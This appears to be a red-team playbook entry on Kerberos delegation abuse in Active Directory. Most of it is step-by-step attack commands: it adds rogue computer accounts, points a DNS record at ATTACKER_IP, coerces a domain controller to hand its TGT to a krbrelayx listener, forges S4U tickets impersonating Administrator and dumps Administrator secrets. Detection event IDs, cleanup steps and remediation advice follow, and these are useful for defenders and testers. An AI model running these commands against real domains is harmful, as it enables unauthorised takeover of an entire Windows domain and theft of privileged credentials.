---
title: "Kerberos Delegation Abuse"
slug: kerberos-delegation-abuse
category: techniques
updated: "2026-10-21"
summary: "Abuse unconstrained, constrained (S4U), and RBCD Kerberos delegation to impersonate privileged users via impacket getST/addcomputer/bloodyAD"
tags: [active-directory, kerberos, privilege-escalation, lateral-movement, red-team, detection]
sensitive: false
source_corpus_id: 0
---

# Kerberos Delegation Abuse

## When to use
BloodHound or LDAP query shows delegation configured on a computer/user you can reach or have written. Three flavors: unconstrained (TGT cached on host), constrained S4U (protocol transition), RBCD (write `msDS-AllowedToActOnBehalfOfOtherIdentity`).

Prereq: valid domain credential, clock sync, DC reachable. For RBCD: write access to target computer object (GenericWrite/GenericAll) or from a coercion relay.

## Key facts / commands

### Find delegation targets
```bash
nxc ldap DC_IP -u USER -p 'PASS' --trusted-for-delegation   # unconstrained
nxc ldap DC_IP -u USER -p 'PASS' --find-delegation           # all delegation types
# PowerView (Windows foothold):
Get-DomainComputer -Unconstrained
```

---

### 3a. Unconstrained Delegation (MITRE T1558 / T1550)
Host with `TRUSTED_FOR_DELEGATION` caches the full TGT of any user who authenticates to it. Compromise the host, coerce a DC to auth to it, extract the DC's TGT.

**Variant A — Existing unconstrained host (Windows, Rubeus):**
```bash
# On the compromised host: monitor inbound TGTs
Rubeus.exe monitor /interval:5 /nowrap
Rubeus.exe dump /nowrap
# Coerce DC → captured DC TGT
export KRB5CCNAME=dc01.ccache
nxc smb dc01.DOMAIN.LOCAL --use-kcache
```

**Variant B — CREATE an unconstrained host from Linux (SeEnableDelegationPrivilege):**
If a compromised user has `SeEnableDelegationPrivilege` + `SeMachineAccountPrivilege`, you can create a new machine account, set it for unconstrained delegation, and capture TGTs remotely with krbrelayx. No need to compromise an existing delegation host.

```bash
# 1. Add machine account
impacket-addcomputer -computer-name 'pwn' -dc-ip DC_IP 'DOMAIN.LOCAL/USER:PASS'
# SAVE the generated password — needed for hash below

# 2. Set TRUSTED_FOR_DELEGATION (requires SeEnableDelegationPrivilege)
bloodyAD -d DOMAIN.LOCAL --host DC_IP -u USER -p 'PASS' add uac 'pwn$' -f TRUSTED_FOR_DELEGATION

# 3. Add DNS record pointing to attacker IP
python3 /opt/krbrelayx/dnstool.py -u 'DOMAIN.LOCAL\USER' -p 'PASS' -r pwn.DOMAIN.LOCAL -d ATTACKER_IP --action add DC_IP

# 4. Add SPN to machine account
python3 /opt/krbrelayx/addspn.py -u 'DOMAIN.LOCAL\USER' -p 'PASS' -s 'cifs/pwn' -t 'pwn$' -dc-ip DC_IP DC_IP

# 5. Wait for DNS propagation (~180s), verify:
dig pwn.DOMAIN.LOCAL @DC_IP

# 6. Convert machine password to NTLM hash
python3 -c "import hashlib,binascii; print(binascii.hexlify(hashlib.new('md4','MACHINE_PASS'.encode('utf-16le')).digest()).decode())"

# 7. Start krbrelayx listener (BLOCKING — run in background/session)
python3 /opt/krbrelayx/krbrelayx.py -hashes :NTLM_HASH

# 8. Trigger coercion (in another session)
coercer coerce -u USER -p 'PASS' -d DOMAIN.LOCAL -t DC_IP -l pwn --always-continue
# OR: python3 PetitPotam.py -target-ip DC_IP -u 'pwn$' -p 'MACHINE_PASS' pwn dc1.DOMAIN.LOCAL

# 9. krbrelayx captures DC$ TGT → .ccache file in CWD
export KRB5CCNAME=DC1\$@DOMAIN.LOCAL_krbtgt@DOMAIN.LOCAL.ccache
impacket-secretsdump -just-dc-user Administrator -k dc1.DOMAIN.LOCAL
```

**Tools required for Variant B:** `bloodyAD` (pip install), `krbrelayx` (git clone dirkjanm/krbrelayx), `coercer` or PetitPotam for coercion. Check `whoami /priv` to confirm SeEnableDelegationPrivilege is present.

Find unconstrained hosts, compromise one, coerce a DC → DC's TGT → domain compromise.

---

### 3b. Constrained Delegation — S4U2Self / S4U2Proxy (MITRE T1558 / T1550)
Account with `msDS-AllowedToDelegateTo` and `TRUSTED_TO_AUTH_FOR_DELEGATION` can impersonate any user to the listed SPNs.

```bash
# Find accounts with constrained delegation (already done above)

# S4U to impersonate admin to target service
getST.py -spn cifs/fileserver.DOMAIN.LOCAL -impersonate Administrator \
  -dc-ip DC_IP DOMAIN.LOCAL/SVC_ACCT:'PASS'
export KRB5CCNAME=Administrator.ccache
nxc smb fileserver.DOMAIN.LOCAL --use-kcache
```

---

### 3c. Resource-Based Constrained Delegation — RBCD (MITRE T1550 / T1098)
Write `msDS-AllowedToActOnBehalfOfOtherIdentity` on a target computer → point it at a computer account you control → S4U to impersonate any user to that target.

```bash
# Step 1: Add a computer account you control (needs MachineAccountQuota > 0)
addcomputer.py -computer-name 'EVIL$' -computer-pass 'EVIL_PASS' \
  -dc-ip DC_IP DOMAIN.LOCAL/USER:'PASS'

# Step 2: Write RBCD on victim computer (bloodyAD)
bloodyAD --host DC_IP -d DOMAIN.LOCAL -u USER -p 'PASS' add rbcd TARGET$ EVIL$

# Step 2 (impacket alternative)
rbcd.py -delegate-from 'EVIL$' -delegate-to 'TARGET$' -action write \
  -dc-ip DC_IP DOMAIN.LOCAL/USER:'PASS'

# Step 3: S4U → impersonate admin → use ticket
getST.py -spn cifs/target.DOMAIN.LOCAL -impersonate Administrator \
  -dc-ip DC_IP 'DOMAIN.LOCAL/EVIL$:EVIL_PASS'
export KRB5CCNAME=Administrator.ccache
nxc smb target.DOMAIN.LOCAL --use-kcache
```

---

## Detection

| Technique | Event IDs | Signal |
|---|---|---|
| Unconstrained | **4768/4769** tied to delegation host; anomalous machine-account auth to non-DC server | DC's `$` account authenticating to a member server |
| Constrained S4U | **4769** for target SPN with impersonation; unusual S4U2Proxy activity | Service requesting ticket for different user identity |
| RBCD write | **5136** on victim computer's `msDS-AllowedToActOnBehalfOfOtherIdentity` | The write itself is the catchable moment |
| RBCD machine create | **4741** (computer account created) | New machine account via MachineAccountQuota |
| S4U ticket use | **4769** for target SPN with impersonation | Delegation host requesting ticket as admin |

MDI flags unconstrained-delegation exposure.

## Gotchas
- **Protected Users** members cannot be delegated — their TGT is never cached on unconstrained hosts; S4U impersonation of them fails.
- **MachineAccountQuota = 0** kills the RBCD-via-new-computer variant. Check before attempting: `nxc ldap DC_IP -u USER -p 'PASS' -M maq`.
- **RBCD write is the loud step** (Event 5136) — the S4U itself is quieter.
- **Protocol transition** (`TRUSTED_TO_AUTH_FOR_DELEGATION`) must be set for constrained delegation to impersonate arbitrary users; without it you can only proxy tickets the user already presented.
- **S4U2Proxy does not honor unconstrained delegation**: the proxy leg is checked against `msDS-AllowedToDelegateTo` (or RBCD on the resource), even when the account carries `TRUSTED_FOR_DELEGATION`. Observed live: `KDC_ERR_BADOPTION` toward `cifs/DC` flipped to success by adding that SPN — see `s4u-stale-computer-abuse`.
- A **stale/orphaned computer object with no `servicePrincipalName`** silently breaks S4U (self-ticket comes back non-forwardable; check `klist -f`). With write access over the object, add an SPN. Full chain + UAC bit table: `s4u-stale-computer-abuse`.
- UAC bits are widely mislabelled: `0x40000` (262144) is `SMARTCARD_REQUIRED`, `0x100000` (1048576)
  is `NOT_DELEGATED`, `0x400000` (4194304) is `DONT_REQUIRE_PREAUTH`, `0x1000000` is protocol
  transition. Writing the wrong one breaks AS-REQ and needs a password reset to recover: `s4u-stale-computer-abuse`.
- Always target by **FQDN**, not IP or short name — Kerberos SPN mismatch causes silent auth failure.
- **`Rubeus dump` without SeTcb exports a zeroed session key** (`Base64(key): AAAA…`): the .kirbi parses, the ccache builds, and every later AP-REQ dies with `KRB_AP_ERR_BAD_INTEGRITY (31)`. Use `Rubeus.exe tgtdeleg /nowrap` — S4U2Self returns a usable session key: see `kerberos-tickets-from-sessions`.

## Cleanup / rollback
- Remove RBCD attribute: `rbcd.py -action remove -delegate-from EVIL$ -delegate-to TARGET$ ...`
- Delete added machine account: `addcomputer.py -computer-name EVIL$ -delete -dc-ip DC_IP DOMAIN.LOCAL/USER:'PASS'`
- Document rollback command and timestamp in findings ledger before executing exploit.

## Remediation (for report)
- **Eliminate unconstrained delegation** entirely; migrate to constrained or RBCD.
- Protected Users group + "Account is sensitive and cannot be delegated" (`NOT_DELEGATED`, 0x100000) on Tier-0 accounts.
- Set **MachineAccountQuota to 0** to block the RBCD-via-new-computer path.
- Audit and lock write access to computer object DACLs (no non-admin GenericWrite/WriteDACL on machine objects).
- Alert on any modification of `msDS-AllowedToActOnBehalfOfOtherIdentity`.

## References
- Source: ADScanPro/Claude-AD (GitHub)
- https://www.thehacker.recipes/ad/movement/kerberos/delegations/
- Relacionado: `kerberoasting-asrep`, `coercion-ntlm-relay`, `ad-acl-abuse`, `ad-opsec-telemetry`, [[adcs-esc1-esc8]], `kerberos-tickets-from-sessions`, `dmsa-badsuccessor-bettersuccessor`, `s4u-stale-computer-abuse`
